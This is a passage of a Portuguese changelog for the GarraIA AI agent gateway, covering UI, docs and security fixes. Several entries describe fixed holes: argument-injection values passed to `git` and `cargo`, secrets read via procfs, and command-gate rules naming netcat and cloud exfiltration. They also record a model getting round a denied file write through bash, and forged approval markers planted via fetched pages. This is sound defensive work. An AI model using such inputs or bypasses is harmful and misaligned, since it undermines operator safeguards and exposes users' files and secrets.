  sem o Tester (#1107).
- **Seis paginas implementadas perdem a tag "Em breve" (#1116).** Providers,
  channels, sessions, settings, diagnostics e logs continuavam marcados como
  por vir na sidebar mesmo com o roteador ja despachando cada um para o seu
  loader real. As duas coisas que de fato nao existem - o sino de
  notificacoes e as abas CLI/Schema do painel direito - mantem a marca, mas
  o titulo agora cita a issue #1116 em vez do plan 0117a, que nao existe.
- **Falha de carregamento passa a dizer o codigo HTTP e o que fazer (#1116).**
  Um helper `renderFetchError` substitui os "Falha ao carregar X." espalhados
  pelos loaders. No caso 401 - o frequente, quando `gateway.api_key` esta
  ligada e o navegador nao tem chave salva - a mensagem aponta para o form
  "Gateway Authentication" do painel direito e o revela, em vez de mandar
  recarregar a pagina. Como o roteador esconde o painel direito nas paginas
  nao-chat, o reveal do 401 traz o painel de volta junto - exibir so o form
  nao valia nada com o ancestral escondido.
- **Hamburger do header volta a fazer algo no desktop (#1123).** O botao e
  renderizado em todas as larguras, mas o handler abria o drawer mobile sem
  checar o viewport: no desktop o unico efeito era o overlay que escurece a
  tela, porque a sidebar ja estava visivel pelo layout flex. Agora o clique
  ramifica por `matchMedia('(max-width: 768px)')` - no mobile continua abrindo
  o drawer, no desktop alterna `collapsed` na sidebar (CSS que ja existia e nao
  era usado por JS). `aria-expanded` acompanha o estado - a sincronizacao mora dentro de
  `openSidebarMobile`/`closeSidebarMobile`, entao fechamentos por caminhos
  pre-existentes (botoes de pagina, itens de sessao, settings) atualizam o
  atributo sem tocar no hamburger - e um listener de
  `resize` limpa `mobile-open` e o overlay ao cruzar o breakpoint, para a gaveta
  nao ficar presa numa janela que cresceu.
- **#1133 a documentacao do 2FA para de prometer uma cifragem que nao existe.**
  Quatro lugares (docs/security.md, o modulo TOTP do mobile, o TOTP do painel
  admin e a doc da store admin) diziam que o segredo do segundo fator era
  guardado cifrado; na verdade ele fica em claro base32 no banco —
  `admin_users.totp_secret` no admin.db e `mobile_users.totp_secret` no
  SQLite do gateway, paridade entre os dois fluxos. A doc agora descreve o
  estado real: a mitigacao e proteger o arquivo de banco (a mesma que o
  token de sessao ja usa), o login do painel admin exige o codigo TOTP
  quando ativado (o /auth/login mobile nao exige), e cifrar o lado admin
  com a chave mestra do painel e a issue #1141.
- **`codeql-triage.yml`: os inputs `state` e `tool` ganham o sentinela `all`, que so `severity` tinha (#1142).** As tres descricoes prometiam um "vazio = todos", mas o Actions substitui string vazia pelo `default:` declarado no input, entao o valor era inalcancavel via API — a mesma lacuna que o PR #890 fechou para `severity` e deixou aberta nas outras duas. O script ja suportava: `fetch_alerts` omite da query todo filtro vazio, entao `--state ""` e `--tool ""` sempre significaram "todos". Faltava o input conseguir entregar vazio. O custo apareceu na triagem do #1142, que precisou disparar o workflow duas vezes (`state=open`, depois `state=fixed`) para responder "o alerta existe em algum estado?", que e uma pergunta so. Nenhum valor existente muda de significado, e as permissoes do job seguem read-only (`security-events: read`, `contents: read`).
- **#1144: o hardening da sonda de voz que o #1098 ja prometia.** A revisao
  do PR #1115 (que entrou por auto-merge armado antes do veredito) achou
  tres lacunas no `GET /api/diagnostics`; as tres fecham aqui. (1) O motivo
  de um veto SSRF sai de um match proprio, campo a campo, e nao do `Display`
  de `SsrfRejection`: `voice.tts`/`voice.stt` sao auth-free sem a chave do
  gateway, e a garantia de que nenhuma variante ecoe a URL crua — com
  `userinfo` embutida — passa a ser estrutural, pinnada por teste. (2) O
  `next_step` de um HTTP 5xx agora e "inspecione os logs do processo", nao o
  comando de subida: o servidor esta de pe, e a `docs/voice.md` e o changelog
  do #1098 ja prometiam esse split. (3) A sonda e single-flight: o lock do
  cache e seguro atravessando a sonda inteira, entao N requests simultaneos
  numa janela de cache frio disparam um par de dials, nao N pares — o
  amplificador que o TTL existe para impedir deixava de valer pela porta dos
  fundos.
- **#1146 as instrucoes de instalacao de voz paravam de citar comandos que nao
  existem.** `docs/voice.md`, os hints do wizard (`garraia init`) e o `next_step`
  do `/api/diagnostics` mandavam rodar `chatterbox-tts serve` e `fwsh serve`:
  a wheel `chatterbox-tts` do PyPI e biblioteca e nao expoe CLI nenhuma, e `fwsh`
  nao existe em pacote algum. A doc tambem apontava para as imagens
  `ghcr.io/garraia/chatterbox` e `ghcr.io/garraia/hibiki`, que nunca foram
  publicadas. Os tres lugares agora descrevem o protocolo que os clientes em
  `garraia-voice` realmente falam: TTS pelo app Gradio `multilingual_app.py` do
  repo `resemble-ai/chatterbox` na porta 7860, e STT pelo `whisper-server` do
  `ggml-org/whisper.cpp` na porta 9090 (com a alternativa de qualquer servidor
  OpenAI-compatible expondo `/v1/audio/transcriptions`). Testes de regressao no
  wizard e no diagnostics impedem os comandos inventados de voltarem.
- **`StartLimitIntervalSec`/`StartLimitBurst` movidos para `[Unit]` no template systemd (#1147).** As duas chaves viviam em `[Service]`, onde o systemd as ignora em silencio (`Unknown key name ... ignoring`) — o circuit breaker de restart do gateway (5 quedas em 60s -> `failed`) nunca existiu de fato, e um crash-loop reiniciava para sempre a cada `RestartSec=5`. Adicionado `tests/systemd/verify_garraia_service.sh`, rodado em CI (`systemd-unit-verify`), que falha se `systemd-analyze verify` reportar qualquer chave ignorada/mal-posicionada no unit.
- Corrige `docker-compose.turboquant.yml`, que montava
  `docs/deployment/config.turboquant.yml` inexistente no repo — o
  `docker compose -f docker-compose.turboquant.yml up` falhava no boot.
  Config criado com provider `llamacpp` (keyless) apontando para o
  servico `llama-turboquant:8080` da rede do compose.
- Corrige `garra about`, que escrevia ANSI incondicional: `about > arquivo`,
  pipe, `NO_COLOR` e `TERM=dumb` recebiam sequencias de escape cruas. A tela
  agora e renderizada por `about_text(style)` a partir do mesmo dono de
  decisao do #942 (`ui::Capabilities::detect()`) — plain recebe ASCII puro,
  sem uma unica sequencia de escape, afirmado em teste.
- Fecha o RUSTSEC-2026-0253 (unsound pop() no lru 0.16.4): o bump do
  `aws-sdk-s3` 1.135.0 -> 1.146.1 moveu a cadeia aws-smithy para versoes
  que exigem lru >= 0.18.2; o Cargo.lock agora traz lru 0.18.4. Os ignores
  do advisory saem dos dois arquivos (`audit.toml` + `deny.toml`) em
  sincronia, como manda a invariante SYNC NOTE.

### Security
- O canal do procfs esta fechado: o processo `garra` passa a rodar
  `prctl(PR_SET_DUMPABLE, 0)` no inicio do `main`, e o kernel trata o
  `/proc/<pid>/environ` dele como root-only. Ate aqui um filho de tool de mesmo
  UID lia o ambiente do pai direto do procfs e alcancava `GARRAIA_JWT_SECRET`,
  `ANTHROPIC_API_KEY` e companhia — o scrub de ambiente do #1075 fechava a
  heranca, nao esse caminho. Medido com controle: sem o fix o filho le o
  segredo, com o fix recebe `EACCES`. Linux e Android; macOS e Windows nao tem
  esse canal. Nao e fail-closed de proposito — num kernel sem o knob o processo
  avisa e segue, porque nao subir o gateway seria trocar um vazamento estreito
  por indisponibilidade total (#1084, ADR 0019).
- O `test_name` do `run_tests` passa a ser validado antes de virar argumento do
  runner. Vinha do modelo e ia cru: `cargo test --config
  'target.<cfg>.runner=...'` aponta um executor de target, que e execucao
  arbitraria. A forma documentada `-p <crate>` segue aceita (#1084).
- **Rotas mutantes de /api/learning/ exigem origem propria e peer local quando nao ha api key (#1093).** Um POST para rollback roda `git revert` no repositorio do dono, mas respondia a qualquer um que alcancasse a porta: o gate de `gateway.api_key` e passa-direto na instalacao default e o CORS `Any` do dev mode deixava uma pagina qualquer do navegador disparar o mutante contra o loopback. Um guarda dedicado cobre POST/DELETE/PATCH/PUT das rotas de learning: Origin de outro esquema do transporte, de outro host, `Origin: null` ou `Sec-Fetch-Site: cross-site` viram 403; Origin ou Host fora da gramatica de authority (path, query, fragmento, userinfo, IPv6 sem colchete fechado, `:` dobrado, porta fora do intervalo) tambem viram 403 — o parse estrito rejeita qualquer sobra, do lado de quem manda e do lado de quem compara; peer nao-loopback sem chave configurada vira 503 fail-closed (mesmo precedente do /metrics); sem ConnectInfo, nao se finge que e loopback. No caso default sem chave, pedido de navegador so entra com `Host` de nome de loopback — ancora anti-DNS-rebinding: um dominio do atacante re-resolvido para 127.0.0.1 faz o navegador mandar Origin e Host iguais ao alias, e so o nome de loopback, que DNS publico nenhum aponta para fora da maquina, distingue o console do alias. Leitura (GET/HEAD/OPTIONS) segue como estava, e com a chave configurada a autenticacao continua sendo so do gate global.
- **O modo `ask` passa a negar `bash` (#1104).** A negacao de `file_write`
  era decorativa: `bash` e execucao arbitraria e o modelo escrevia o arquivo
  pelo shell (`printf ... > arquivo`), contornando a promessa "apenas
  perguntas" do modo padrao de Telegram/Discord/WhatsApp. Leitura (`file_read`,
  `list_dir`, `repo_search`, `web_search`) segue livre. `run_tests` nao e
  `bash`: executa toolchains fixas com nome de programa fixo, e continua
  permitido.
- **A allowlist do modo `orchestrator` passa a valer (#1110).** O modo
  declarava `allowed` com seis ferramentas (`bash`, `file_read`, `file_write`,
  `repo_search`, `web_search`, `web_fetch`), mas `whitelist_mode: false`
  fazia `ToolGate::permite` liberar qualquer ferramenta e a lista nunca era
  lida — no modo de maior orcamento do sistema (`max_tool_loops: 100`). A
  correcao e so fazer a lista valer: o proprio prompt do modo ja anuncia
  exatamente essas seis, entao nenhuma capacidade que o modo prometia foi
  retirada. Um teste trava o comportamento nas duas direcoes.
- **O lockout de TOTP do painel admin virou duravel (#1140).** A contagem de
  codigos errados (5 em 15 minutos) vivia num `HashMap` dentro do processo:
  reiniciar o gateway, atingir outra instancia ou usar processos
  independentes zerava o contador e devolvia o brute force de um codigo de 6
  digitos a quem ja tinha a senha. Agora ela mora na tabela `totp_attempts`
  do `admin.db`, com limpeza da janela expirada na mesma transacao em que
  conta — duas instancias sobre o mesmo banco compartilham um so orcamento
  de tentativas. Contagem ilegivel virou recusa fechada (500) em vez de "nao
  esgotou", e uma tentativa avaliada que nao consegue ser registrada tambem
  recusa: um chute de graca era o mesmo buraco por outro caminho. O custo
  aceito e o inverso do anterior: o dono espera a janela de 15 minutos, sem
  atalho por restart.
- **O segredo TOTP do painel admin passa a ser cifrado no `admin.db`
  (#1141).** Ele ficava em claro (base32) na coluna `admin_users.totp_secret`
  e agora e gravado em `totp_secret_enc`/`totp_secret_nonce` com AES-256-GCM
  sob a chave mestra do painel — a mesma que `admin/secrets.rs` ja usa para
  as chaves de provider no mesmo arquivo. Isso tira o comprometimento
  **duravel** do 2FA: o segredo em claro sobrevivia a expiracao da sessao e a
  troca de senha. Banco existente migra sozinho na primeira leitura (lazy
  upgrade forward-only, que zera a coluna antiga) — nao ha passo de operador.
  Decifrar falhando e indisponibilidade, nao "2FA desligado": trocar a chave
  mestra sem re-cifrar recusa o login em vez de abrir o painel so com a
  senha.
- **O re-key da chave mestra do painel passa a levar o segredo do 2FA junto
  (#1141).** Cifrar o segredo criou uma dependencia da chave mestra que a
  rotacao de parametros KDF nao conhecia: ela re-cifrava `secrets` e
  `secret_versions` e deixava `admin_users.totp_secret_enc` sob a chave
  antiga, o que virava HTTP 500 permanente no login de todo admin com 2FA
  ligado. As colunas do 2FA entram na mesma transacao do re-key, e um
  segredo que nao decifra com a chave legada aborta o re-key inteiro em vez
  de gravar parametros que nao abrem nada. Um `master.key` ilegivel tambem
  deixou de ser substituido em silencio: ele e preservado como
  `master.key.unreadable` com aviso no log.
- A varredura de segredos e o redactor de logs passam a cobrir o formato
  stateless dos installation tokens do GitHub (`ghs_` com pontos no corpo,
  ~520 chars; rollout 2026). `varredura-segredos.py` nao tinha padrao `ghs_`
  nenhum — token vazado passava batido; o redactor cobria `ghs_`, mas a classe
  de caracteres parava no primeiro ponto e vazava o restante para o log.
  Padroes na forma recomendada pelo GitHub (`ghs_` seguido de
  `[A-Za-z0-9.\-_]{36,}` no scanner), cobrindo stateful (40 chars) e
  stateless; tokens seguem tratados como opacos.
- **Adapters MQTT, Home Assistant e GPIO namespaceiam o id de registro (#1168).**
  `valida_segmento_topico` do adapter MQTT so recusava segmento vazio, `/`,
  `+` e `#` — `:` e `.` continuavam validos, os mesmos separadores usados
  pela convencao de id de outros adapters (`serial:<id>` e o
  `<dominio>.<objeto>` do Home Assistant). Um dispositivo MQTT malicioso ou
  mal configurado que publicasse um manifesto com esse formato de `id`
  reivindicava a mesma chave no `DeviceRegistry` compartilhado, e
  `DeviceRegistry::register` substituia o ocupante em silencio — um
  `digital_write` enderecado a um dispositivo ja adotado por outro
  transporte passaria a sair por um broker diferente. O adapter GPIO tinha o
  mesmo defeito por outra porta: o id da config aceita `.`, entao um
  `light.sala` declarado nos pinos do Pi colidia com o `entity_id` nativo de
  uma entidade do Home Assistant.
  Os tres adapters agora registram sob namespace proprio (`mqtt:<id>`,
  `ha:<entity_id>`, `gpio:<id>`) em vez do id bruto/nativo, fechando o
  conjunto com o `serial:<id>` que a #1130 ja tinha. Com os quatro
  transportes namespaceados, a colisao entre adapters deixa de ser uma
  coincidencia a evitar e vira estruturalmente impossivel, independente do
  que um dispositivo anuncie. O `DeviceStateStore` e o `HardwareEventBus`
  (motor de automacoes, #1128) seguem o mesmo id namespaceado, para ficar
  consistente com o que `device_list` mostra ao agente.
  `DeviceRegistry::register` passa a ser documentado como a variante
  intencional de "sim, isto deve sobrescrever" (reconexao MQTT, reentrega de
  estado do Home Assistant), com `register_if_absent` — fail-closed, recusa
  a colisao em vez de substituir — como a alternativa para quem registra uma
  vez so.
  O motor de automacoes (#1128) foi reconciliado com o namespace: o
  `domain` do contexto de condicao volta a ser derivado do id nativo
  (`ha:light.sala` da `light`, nao `ha:light`), senao uma condicao
  `domain == "light"` parava de casar em silencio e uma guarda negativa
  (`domain != "lock"`) virava sempre verdadeira — fail-open numa condicao
  escrita para barrar a acao. O `entity_id` do contexto segue sendo o id de
  registro namespaceado.
  **Migracao:** quem ja tinha specs de automacao escritas precisa
  reprefixar `trigger.entity` e `action.device` para o namespace do
  transporte que originou o dispositivo (`sensor.garagem` vira
  `ha:sensor.garagem`, `sensor-1` vira `mqtt:sensor-1`, e assim para
  `gpio:` e `serial:`) — o casamento e por string exata, entao uma regra
  com id antigo simplesmente nunca dispara. O id correto e o mesmo que a
  tool `device_list` mostra. Na carga da spec o motor emite `WARN` quando
  um `trigger.entity` ou `action.device` vem sem prefixo de transporte.
  Sem impacto em producao: `garraia-hardware` nunca foi lancado (todo o
  slice de hardware, incluindo automacoes e os adapters serial/GPIO, chegou
  depois da tag v0.4.1).

## [0.4.1] - 2026-09-09

Release de canais e de seguranca. Sete canais que estavam escritos mas nunca
chamados — Google Chat, Teams, LINE, IRC, Signal, Matrix e OpenClaw — passaram
a subir de verdade, e o CI passou a compilar e testar as cinco features de
canal que ninguem compilava. Com eles ligados, tres buracos que so o WhatsApp
tinha exposto viraram trabalho proprio: o webhook do WhatsApp aceitava
qualquer POST sem verificar assinatura, num canal que ja estava em producao; a
aprovacao humana de um comando de risco valia para o turno inteiro em vez de
para o comando aprovado; e o `GET /api/channels` reportava os quatro canais
push como offline para sempre, porque canal push nao entra no registry por
desenho.

Os dois de seguranca sairam maiores do que a descricao do issue sugeria,
porque a revisao achou em cada um um segundo buraco atras do primeiro. No
WhatsApp, verificar a assinatura nao bastava: o roteamento ainda escolhia o
canal pelo `phone_number_id` do corpo, entao quem tivesse o app secret de um
canal fazia a resposta sair com o `access_token` de outro. Na aprovacao,
recusar o marcador vindo do texto do modelo nao bastava: nem todo resultado de
ferramenta vem deste processo — uma pagina buscada pelo `web_fetch` ou a
resposta de um servidor MCP tambem viram resultado de ferramenta —, e com a
impressao digital sendo um hash de entradas publicas o atacante pre-computava
o marcador de um comando escolhido por ele. A impressao digital passou a ser
um HMAC com chave aleatoria por processo.

O gate de comandos fechou os fake-negativos que a auditoria do hardening
anterior tinha deixado documentados como residuo — script-file, `xargs -a`,
`awk` com `system()`, o `e` do GNU sed, `find -exec`, netcat e os verbos de
exfiltracao das CLIs de nuvem —, mais dois que a revisao deste ciclo achou:
`bash < script.sh` e a forma longa dos flags de wrapper que levam valor. Nada
disso ampliou deny-list por substring: sao regras por programa, com o script
tokenizado com aspas respeitadas, e cada uma tem teste do falso positivo que
ela nao pode causar. Do lado do app, o `/ws` passou a emitir o turno enquanto
ele acontece (`delta`, `tool_started`, `tool_finished`, `stopped`) e a aceitar
cancelamento; a metade Flutter disso segue em aberto.

Fechando o ciclo, o `sha` do rollback de skill deixou de ir cru para o `git`.
Nenhum shell estava envolvido, mas o `git` le um valor comecando com `-` como
opcao: um `POST` com `{"sha": "--output=/caminho"}` fazia o `git revert`
truncar aquele arquivo para zero byte, num modulo que e auth-free por
politica. O mesmo valor derrubava a task quando um caractere multi-byte caia
na fronteira que o codigo fatiava. A revisao mediu que o separador `--` nao
defende o `revert` — ele repassa ao parser de revisoes o que nao consumiu —,
entao quem fecha esse caminho e a validacao do formato, sozinha.

### Added
- **`garraia update` avisa de binarios antigos no PATH (#1030).** O update
  trocava so o proprio binario; um `/usr/bin/garraia` de outra instalacao
  seguia la, intocado e sem aviso — e era ele que scripts, cron e terminais
  com PATH diferente passavam a rodar. Depois de atualizar, o comando varre
  os diretorios do PATH e os de sistema (`/usr/local/bin`, `/usr/bin`) por
  outros `garraia`/`garra`, pergunta a versao de cada um (com timeout) e
  avisa os que diferem, com caminho, versao, se ele vem antes ou depois do
  atualizado no PATH e o comando para remover. `garraia update
  --check-binaries` roda so a varredura, sem baixar nada.
- **`web_search` funciona sem chave, via SearXNG self-hosted (#1034).** A tool
  era acoplada a API do Brave e so entrava no runtime com `BRAVE_API_KEY`;
  sem a chave o agente nao tinha busca nenhuma. O backend virou plugavel
  (`SearchBackend::{Brave, Searxng}`), com a nova secao `agent.web_search`
  (`backend: brave|searxng`, `searxng_url`, ou `GARRAIA_SEARXNG_URL`). Sem a
  secao a regra e a de sempre (Brave com chave); sem chave e com URL, SearXNG;
  `backend` explicito ganha e, se faltar o que ele precisa, a tool fica de
  fora e `garra config check` aponta. O SearXNG (`/search?format=json`)
  devolve `title`/`url`/`content` mapeados para o mesmo schema do Brave; a URL
  passa pelo guard de SSRF com loopback e LAN liberados e link-local/metadata
  de nuvem bloqueados, com cliente pinado como o `web_fetch`.
- **Ferramenta `garra_status`: o agente passa a conseguir descrever o proprio
  runtime (#1035).** Perguntado o que era, o Garra no celular respondia que "nao consegue
  inspecionar o estado interno do runtime a partir desta conversa" — e estava
  certo, nada permitia: `/api/health` e `/api/capabilities` existem para o console,
  `web_fetch` recusa loopback por desenho (guard de SSRF) e `bash` teria de
  adivinhar host e porta. A tool le o mesmo `AppState` daqueles endpoints (versao,
  uptime, provider e modelo ativos, ferramentas registradas, features, canais,
  modo e diretorio da sessao) sem fazer requisicao nenhuma, entao a superficie de
  SSRF fica onde estava. Sem segredo na saida: ids de provider e nomes de modelo,
  nunca chaves. A persona menciona as ferramentas, para o modelo usa-las antes de
  dizer que nao consegue.
- **`garra chat` registra as mesmas ferramentas do gateway (#1036).** A CLI
  registrava quatro tools (`file_read`, `file_write`, `bash`, `git_diff`) e o
  prompt do sistema listava-as a mao; `list_dir`, `repo_search`, `run_tests`,
  `web_fetch`, `web_search` e `code_review` ficavam de fora. Agora o conjunto e
  o do gateway mais `git_diff` — `run_tests` com confirmacao como o `bash`,
  `web_search` so com a chave do Brave, `code_review` com o provider e modelo
  da sessao — e a secao de ferramentas do prompt e gerada de `tool_names()`,
  para nunca mais anunciar o que nao existe. `schedule_*` seguem so no
  gateway, porque o chat nao abre `SessionStore`.
- **Copiar mensagem, codigo, memoria e log com um toque (#1041).** Relato de
  campo da v0.4.0: nao havia como copiar uma mensagem inteira — o texto do
  assistente era selecionavel por long-press sem nenhuma dica, e a bolha do
  usuario era `Text` puro. Toda bolha ganha um botao de copiar ao lado do
  horario e a do usuario vira selecionavel; bloco de codigo cercado ganha o
  proprio botao, que copia so o codigo; tocar numa memoria abre o texto completo
  com botao Copiar; o log da Activity tambem copia. Um so helper
  (`copyToClipboard`) para o app inteiro, com testes que interceptam
  `Clipboard.setData`.
- **`DELETE /api/memory/{id}` e apagar memoria pelo app (#1043).** Da para buscar
  na memoria, nao dava para apagar uma: `MemoryStore::delete_entry` existia e so
  a CLI usava; o `/api/*` do celular so tinha `DELETE /api/memory`, que apaga a
  sessao inteira. `MemoryProvider` ganha `delete_entry`, a rota devolve 204/404/
  503, e a folha de memoria do app ganha Apagar com confirmacao (aviso extra
  quando a entrada esta fixada, porque o store nao consulta o pin). Editar fica
  de fora: sem update no store, seria apagar-e-recriar com re-embedding.
- gateway: o `/ws` passa a emitir o turno enquanto ele acontece. Com
  `"stream": true` na mensagem, o cliente recebe `delta` a cada pedaco de
  texto e `tool_started`/`tool_finished` no ciclo de vida de cada ferramenta,
  e pode cancelar o turno com `{"type":"stop"}` — que responde `stopped` e
  nao persiste o parcial. Sem a flag, a sequencia de frames e a de sempre: so
  o `message` final. Como efeito, o socket passa a ser lido durante o turno,
  entao o heartbeat deixa de passar fome num turno longo. (#1047)
- canais: o Google Chat passa a ter rota. `POST /webhooks/google-chat`
  autentica cada requisicao pelo JWT RS256 que o Google manda no
  `Authorization`, conferindo assinatura, emissor e **audiencia** contra o
  JWK Set publico do `chat@system.gserviceaccount.com`. A audiencia e
  obrigatoria e o canal e recusado no boot sem ela: todo webhook do Chat,
  de toda app, e assinado pela mesma chave do Google, entao sem conferir o
  `aud` um token legitimo emitido para a app de outra pessoa passaria. As
  chaves publicas ficam num cache que se renova sozinho, com piso entre
  buscas para o `kid` do token — que quem manda a requisicao controla — nao
  virar gatilho de trafego de saida. `garra config check` ganha checagem
  propria dos dois campos. (#1050)
- canais: o IRC passa a ser registrado quando ha uma secao
  `[channels.<nome>]` com `channel_type = "irc"` e ao menos uma sala. A porta
  default passa a seguir o `use_tls` (6697 com, 6667 sem) em vez de 6667
  fixo, que apontaria TLS para a porta em claro. `garra config check` ganha
  avisos para servidor ausente, lista de salas vazia, e `use_tls` com a porta
  6667 — nenhum deles alcancado pela checagem generica, que procura token, e
  o IRC nao tem token. (#1050)
- canais: o LINE passa a ter rota. `POST /webhooks/line` verifica a assinatura
  `X-Line-Signature` sobre os **bytes crus** do corpo antes de qualquer parse,
  e e a assinatura — nao um campo do corpo, que quem manda controla — que
  decide de qual canal LINE configurado e o webhook. Todo modo de falha
  responde o mesmo 403 com o mesmo corpo, para o erro nao virar um oraculo.
  O `LineChannel` tinha `impl Channel` e a verificacao de assinatura (#1051)
  desde antes, e nenhum call-site. `garra config check` ganha checagem propria
  dos dois segredos: a generica procura `bot_token`/`access_token`/`app_token`
  e nao alcancava `channel_access_token` nem `channel_secret`. (#1050)
- canais: o Matrix passa a ser registrado quando ha uma secao
  `[channels.<nome>]` com `channel_type = "matrix"`. O `MatrixChannel` tinha
  `impl Channel` e sync loop desde antes, e nenhum call-site. `garra config
  check` ganha a env var que faltava para o token (`MATRIX_ACCESS_TOKEN`, sem
  a qual a falta dele saia em silencio) e um aviso para `homeserver_url`
  ausente, que nao e credencial e por isso escapava da checagem generica.
  (#1050)
- canais: o bridge OpenClaw passa a ser construido de fato quando ha uma
  secao `[channels.<nome>]` com `channel_type = "openclaw"` e `enabled = true`
  dos dois lados. Ate agora `state.openclaw_client` era `None` constante e as
  quatro rotas `/api/openclaw/*` caiam todas no ramo "nao configurado", com o
  cliente completo — loop de reconexao, conversao nos dois sentidos, status —
  sem ninguem para construi-lo. `garra config check` ganha um aviso para a
  armadilha dos dois `enabled` independentes e para `ws_url` que nao e
  WebSocket. (#1050)
- canais: o Signal passa a ser registrado de verdade quando ha uma secao
  `[channels.<nome>]` com `channel_type = "signal"`. O `SignalChannel` tinha
  `impl Channel`, polling do daemon signal-cli e o guard `vet_signal_cli_url`
  desde antes, e nenhum call-site. Como o daemon e local e sobe por fora,
  falha de conexao no boot segue o retry com backoff do Telegram em vez de
  ser terminal. `garra config check` ganha aviso proprio: o Signal nao tem
  token, entao a checagem generica nao o alcancava e um canal pela metade
  saia sem um unico achado. (#1050)
- canais: o Microsoft Teams passa a ter rota. `POST /webhooks/teams` autentica
  cada requisicao pelo JWT RS256 do Bot Framework, conferindo assinatura,
  emissor e audiencia (o `app_id` do bot) contra o JWK Set publico. O `app_id`
  e obrigatorio e o canal e recusado no boot sem ele: todos os tokens do Bot
  Framework sao assinados pelas mesmas chaves, entao sem `aud` um token
  emitido para o bot de outra pessoa passaria. (#1050)
- **Nova tool MCP `garra_agent`: agente completo com ferramentas, opt-in do
  operador.** O servidor MCP (`garra mcp-server`) continua expondo o
  `garra_ask` LLM-only como antes; quando o operador inicia o processo com
  `GARRAIA_MCP_ENABLE_TOOLS=1`, `tools/list` passa a anunciar tambem o
  `garra_agent`, que roda um turno de agente completo em sessao nova por
  chamada — bash (sem canal de confirmacao; com o hardening #1075 o tier
  de risco e fail-closed: comandos sensiveis sao BLOQUEADOS, e o filho
  herda so a allowlist de env — ver fragmento em `security/`), file_read,
  file_write, web_fetch, git_diff e web_search (com chave Brave). Sem a env,
  nem o anuncio nem o dispatch existem: o servidor rejeita `garra_agent` como
  tool desconhecida e o comportamento fica identico ao de hoje.

  A resposta vem no envelope `garra.agent.v1`, com o mesmo formato do
  `garra.ask.v1` mais `session_id` e `tool_calls` (nome, duracao, sucesso,
  resumo — ja redigidos na origem), tambem em falha e timeout, para o host MCP
  ver o que o agente executou. `GARRAIA_MCP_MAX_TIMEOUT_SECS` passa a limitar
  tambem a nova tool (teto proprio de 1800s; default 300s). O handler mora em
  `mcp_agent.rs`, modulo novo que os testes de auditoria de `mcp_server.rs`
  nao escaneiam por desenho — o arquivo de dispatch continua sem registrar
  ferramenta, sem spawnar processo e sem escrever no stdout.

  O system prompt default do agente obriga a relatar na resposta final
  qualquer ferramenta que falhar ou for bloqueada — nunca reportar sucesso
  sem saida real e nunca contornar silenciosamente um bloqueio de seguranca
  (observado em repro real: `file_write` recusado e contornado via redirect
  bash, com a falha omitida da prosa; ver issue #1075).

### Changed
- console web: as chamadas para `/api/*` passam a levar `Authorization:
  Bearer` com a `gateway.api_key` guardada, a mesma que o console ja mandava
  como `?token=` no WebSocket. Sem chave configurada nada muda. Prepara o
  gate do REST, que entra em seguida. (#1045)
- docs: `hardening-gateway.md`, `auth-config.md`, `mobile-qa-checklist.md` e o
  README do app passam a descrever o gate do REST como ele ficou: com
  `gateway.api_key` configurada, `/api/*` exige `Authorization: Bearer`, com
  `/api/health`, `/api/capabilities` e `/api/auth-check` abertas para o
  onboarding funcionar antes de haver chave. Sem chave configurada, nada
  muda. (#1045)

### Fixed
- **`POST /api/sessions` aplica `mode` e `working_dir` em vez de engoli-los (#1028).**
  O corpo aceitava qualquer campo e descartava o que nao conhecia: `{"mode":
  "search"}` devolvia 201 e a sessao nascia sem politica nenhuma — a escrita de
  arquivo que o modo devia bloquear passava — e `working_dir` nunca chegava as
  ferramentas de arquivo (o handler que o aceitava nunca foi roteado). Agora
  `mode` e validado pela mesma funcao do `POST /api/mode/select` (nativos e
  customizados), gravado como modo escolhido antes da resposta e ecoado nela;
  `working_dir` passa por `project_root::confine` como o `path` de projeto e a
  resposta ecoa o canonicalizado. Nome de modo desconhecido ou diretorio fora
  das raizes e 400 sem criar sessao; `mode` sem `session_store` e 503 em vez de
  fingir que aplicou. Quem nao manda nenhum dos dois nao ve diferenca.
- **`GET /v1/models` lista os modelos que o gateway de fato serve (#1029).** A
  resposta era uma lista fixa (`gpt-4`, `gpt-3.5-turbo`, `claude-3-opus`, ...)
  que nao lia a config: um cliente OpenAI-compatible (VS Code, Continue) listava,
  escolhia um e recebia 500 do provider real. Agora a lista sai dos providers
  registrados — o modelo configurado de cada um — filtrada pela mesma regra de
  roteamento que `POST /v1/chat/completions` aplica ao campo `model`: entra o
  modelo do provider default e qualquer modelo cujo prefixo (`openrouter/auto`,
  `anthropic/...`) ja o leve ao provider certo; um nome sem prefixo num provider
  que nao e o default fica de fora, porque nenhum id o alcancaria. `owned_by`
  passa a ser o id do provider no GarraIA.
- **Quatro ferramentas do agente existiam e nunca foram registradas; e o
  diretorio da sessao nao chegava ao turno HTTP (#1033, #1035).** `list_dir`,
  `repo_search`, `run_tests` e `code_review` tinham schema e testes verdes, mas o
  unico `new()` delas no repo era dentro dos proprios testes — as whitelists dos
  modos `search`, `debug` e `review` anunciavam `list_dir` e `repo_search` que o
  modelo nunca recebia. Agora entram no bootstrap do gateway (`code_review` com o
  provider e modelo default do boot). E `exec_context_for` passou a levar
  `SessionState::working_dir` para o `ExecContext`: antes todo turno via
  `/api/sessions/{id}/messages` saia sem diretorio, e o `resolve_tool_path`
  recusava qualquer caminho relativo — o Garra no celular dizia que nao conseguia
  olhar os proprios arquivos, e nao conseguia mesmo. As tres passam pelo
  mesmo `resolve_tool_path` do `file_read` (relativo ao diretorio da sessao,
  `..` recusado, e sem sessao o erro diz que resolveu contra o CWD do
  processo), `repo_search`
  busca no diretorio da sessao e `run_tests` respeita
  `agent.tool_confirmation_enabled` como o `bash` — roda `npm test`, que
  executa o que o `package.json` mandar. O modo `debug` ganha `run_tests` e o
  `review` ganha `code_review` na whitelist.
- **O aviso de recall vazio nomeia a causa certa (#1037).** Quando o indice
  vetorial achava vizinhos e nenhum sobrevivia ao reescopo, o log culpava
  "troca de modelo de embeddings sem reindexacao" em todos os casos — inclusive
  no mais comum, sessao nova com memoria de outras sessoes, onde reindexar nao
  muda nada. Agora o store conta os candidatos por modelo antes de avisar:
  `WARN` de troca de modelo so quando nenhum candidato tem o modelo ativo
  (com os modelos encontrados); `INFO` "fora do escopo pedido" quando a
  memoria existe com o modelo certo mas e de outra sessao, com os filtros
  aplicados (tenant, sessao, continuidade); e `WARN` de vetor orfao quando o
  indice aponta para ids sem linha. A secao Isolamento de `docs/src/memory.md`
  passa a documentar os quatro filtros do recall — inclusive o de `session_id`,
  que era o omitido — e o que `memory.shared_continuity` faz de fato (#1038).
